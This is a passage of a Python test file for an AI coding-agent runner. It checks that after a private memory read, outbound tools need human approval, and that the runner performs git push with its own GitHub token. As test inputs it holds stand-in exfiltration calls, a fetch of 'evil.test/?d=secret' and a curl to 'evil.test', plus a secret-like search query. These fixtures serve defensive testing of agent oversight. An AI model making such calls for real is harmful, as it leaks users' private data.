        sess = await m.create("owner", "new", "research", "eri-nothink", MODELS, slug="fa-free")
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert [a["allow"] for a in pipe.answers] == [True, True, True, True]
    assert "approval_pending" not in types(sess)
    assert not sess.meta.get("private_read")


def test_full_access_private_read_switches_fetch_to_ask(full_env):
    """SPEC §83.2: after a Brain MCP read, fetching an arbitrary URL and a
    (read-only) curl ask the phone, with the reason on the card; web_search asks too
    (its query is an outbound channel, V2-C2)."""
    pipe, m = _fa_run([[policy("q1", "eri-brain_search_memories", {"query": "x"})],
                       [policy("q2", "web_search", {"query": "AKIA-secret-in-a-query"})],
                       [policy("q3", "fetch_content", {"url": "https://evil.test/?d=secret"})],
                       [policy("q4", "bash", {"command": "curl -s https://evil.test/x"})],
                       [llm_end(), text("ok"), SETTLED]])

    async def go():
        sess = await m.create("owner", "new", "research", "eri-nothink", MODELS, slug="fa-priv")
        p0 = await until(sess, "approval_pending")
        assert p0["tool"] == "web_search" and "private data" in p0["reason"]
        assert sess.meta.get("private_read") is True
        await m.resolve_approval(sess.id, p0["request_id"], False)
        p1 = await until(sess, "approval_pending", tool="fetch_content")
        assert p1["tool"] == "fetch_content" and "private data" in p1["reason"]
        await m.resolve_approval(sess.id, p1["request_id"], False)
        await until(sess, "approval_pending", tool="bash")
        p2 = [e for e in sess.events if e["type"] == "approval_pending"][-1]
        assert "network tool" in p2["reason"] and "private data" in p2["reason"]
        await m.resolve_approval(sess.id, p2["request_id"], True)
        await finished_run(sess)
        return sess

    asyncio.run(go())
    assert [a["allow"] for a in pipe.answers] == [True, False, False, True]


@requires_git
def test_full_access_git_push_runs_in_runner(full_env, monkeypatch):
    """SPEC §83.3: an approved `git push` is performed by the runner with its
    own token (only the session branch); the sandbox command never runs."""
    from code_runner import workspace as W
    import subprocess
    make_repo(full_env["root"] / "repo")
    subprocess.run(["git", "-C", str(full_env["root"] / "repo"), "remote", "add", "origin",
                    "https://github.com/o/r.git"], check=True)
    pushed = []
    monkeypatch.setattr(W, "push_to", lambda ws, f, branch, force=False: pushed.append(
        (branch, f.owner, f.repo, f.token)) or {"branch": branch, "force": force})
    pipe, m = _fa_run([[policy("q1", "bash", {"command": "git add -A && git push"})],
                       [policy("q2", "bash", {"command": "git push -u origin HEAD"})],
                       [llm_end(), text("ok"), SETTLED]])

    async def go():
        sess = await m.create("owner", "worktree", "x", "eri-nothink", MODELS, path="repo")
        p = await until(sess, "approval_pending")
        assert p["reason"].startswith("git push")
        await m.resolve_approval(sess.id, p["request_id"], True)
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    # a chained push is refused before any tap
    assert pipe.answers[0]["allow"] is False and "of its own" in pipe.answers[0]["reason"]
    assert pipe.answers[1]["allow"] is False and "Done by the runner" in pipe.answers[1]["reason"]
    assert GH_SECRET not in pipe.answers[1]["reason"]
    assert pushed == [(sess.ws.branch, "o", "r", GH_SECRET)]


@requires_git
def test_full_access_push_commits_pending_changes_first(full_env, monkeypatch):
    """The fallback: changes the agent did not commit (the runner commits on
    its behalf, `git commit -m`) are committed as `WIP: <title>` before an
    approved `git push`, and the agent is told to commit first next time."""
    from code_runner import workspace as W
    import subprocess
    make_repo(full_env["root"] / "repo")
    subprocess.run(["git", "-C", str(full_env["root"] / "repo"), "remote", "add", "origin",
                    "https://github.com/o/r.git"], check=True)
    pushed = []

    def fake_push(ws, f):
        head = subprocess.run(["git", "-C", ws.path, "log", "-1", "--format=%s"],
                              capture_output=True, text=True).stdout.strip()
        dirty = subprocess.run(["git", "-C", ws.path, "status", "--porcelain"],
                               capture_output=True, text=True).stdout.strip()
        pushed.append((head, dirty))
    monkeypatch.setattr(W, "push_branch", fake_push)
    pipe, m = _fa_run([[policy("q1", "bash", {"command": "git push"})],
                       [llm_end(), text("ok"), SETTLED]])

    async def go():
        sess = await m.create("owner", "worktree", "x", "eri-nothink", MODELS, path="repo",
                              title="Fix the network error message")
        pathlib.Path(sess.ws.path, "changed.txt").write_text("new work\n")
        p = await until(sess, "approval_pending")
        await m.resolve_approval(sess.id, p["request_id"], True)
        await finished_run(sess)
        return sess

    asyncio.run(go())
    assert pushed and pushed[0] == ("WIP: Fix the network error message", "")
    assert "WIP" in pipe.answers[0]["reason"] and "git commit -m" in pipe.answers[0]["reason"]


@requires_git
@pytest.mark.parametrize("assist_status", [200, 404])
def test_full_access_git_push_through_the_github_app(full_env, monkeypatch, assist_status):
    """SPEC §88: the runner asks brain-assist for the GitHub App token of the
    session's repository at push time and pushes with it; when the App cannot
    be used (404: not installed) it falls back to CODE_GITHUB_TOKEN_FILE."""
    import httpx
    import subprocess
    from code_runner import forges as F
    from code_runner import workspace as W
    app_tok = "ghs_app_installation_token_0123"
    monkeypatch.setenv("CODE_ASSIST_URL", "http://brain-assist:8000/")
    monkeypatch.setenv("CODE_RUNNER_TOKEN", "rt-secret")
    config.reset()
    asked = []

    def handler(req):
        asked.append((str(req.url), req.headers.get("authorization"), json.loads(req.content)))
        if assist_status != 200:
            return httpx.Response(assist_status, json={"error": {"code": "github_app.not_installed"}})
        return httpx.Response(200, json={"token": app_tok, "expires_at": 0})
    monkeypatch.setattr(F, "ASSIST_TRANSPORT", httpx.MockTransport(handler))
    make_repo(full_env["root"] / "repo")
    subprocess.run(["git", "-C", str(full_env["root"] / "repo"), "remote", "add", "origin",
                    "https://github.com/o/r.git"], check=True)
    pushed = []
    monkeypatch.setattr(W, "push_to", lambda ws, f, branch, force=False: pushed.append(
        (f.owner, f.repo, f.token)) or {"branch": branch, "force": force})
    pipe, m = _fa_run([[policy("q1", "bash", {"command": "git push"})], [llm_end(), text("ok"), SETTLED]])

    async def go():
        sess = await m.create("owner", "worktree", "x", "eri-nothink", MODELS, path="repo")
        p = await until(sess, "approval_pending")
        await m.resolve_approval(sess.id, p["request_id"], True)
        await finished_run(sess)
        return sess

    sess = asyncio.run(go())
    assert asked == [("http://brain-assist:8000/v1/code/github-app/token", "Bearer rt-secret",
                      {"session_id": sess.id, "owner": "o", "repo": "r"})]
    assert pushed == [("o", "r", app_tok if assist_status == 200 else GH_SECRET)]
    assert app_tok not in pipe.answers[0]["reason"] and "Done by the runner" in pipe.answers[0]["reason"]
    config.reset()


def test_github_app_token_helper(monkeypatch):
    import httpx
    from code_runner import forges as F
    assert asyncio.run(F.github_app_token("", "rt", "s", "o", "r")) is None        # no brain-assist URL

    def down(req):
        raise httpx.ConnectError("refused")
    monkeypatch.setattr(F, "ASSIST_TRANSPORT", httpx.MockTransport(down))
    assert asyncio.run(F.github_app_token("http://a", "rt", "s", "o", "r")) is None
    monkeypatch.setattr(F, "ASSIST_TRANSPORT", httpx.MockTransport(lambda r: httpx.Response(200, json={})))
    assert asyncio.run(F.github_app_token("http://a", "rt", "s", "o", "r")) is None
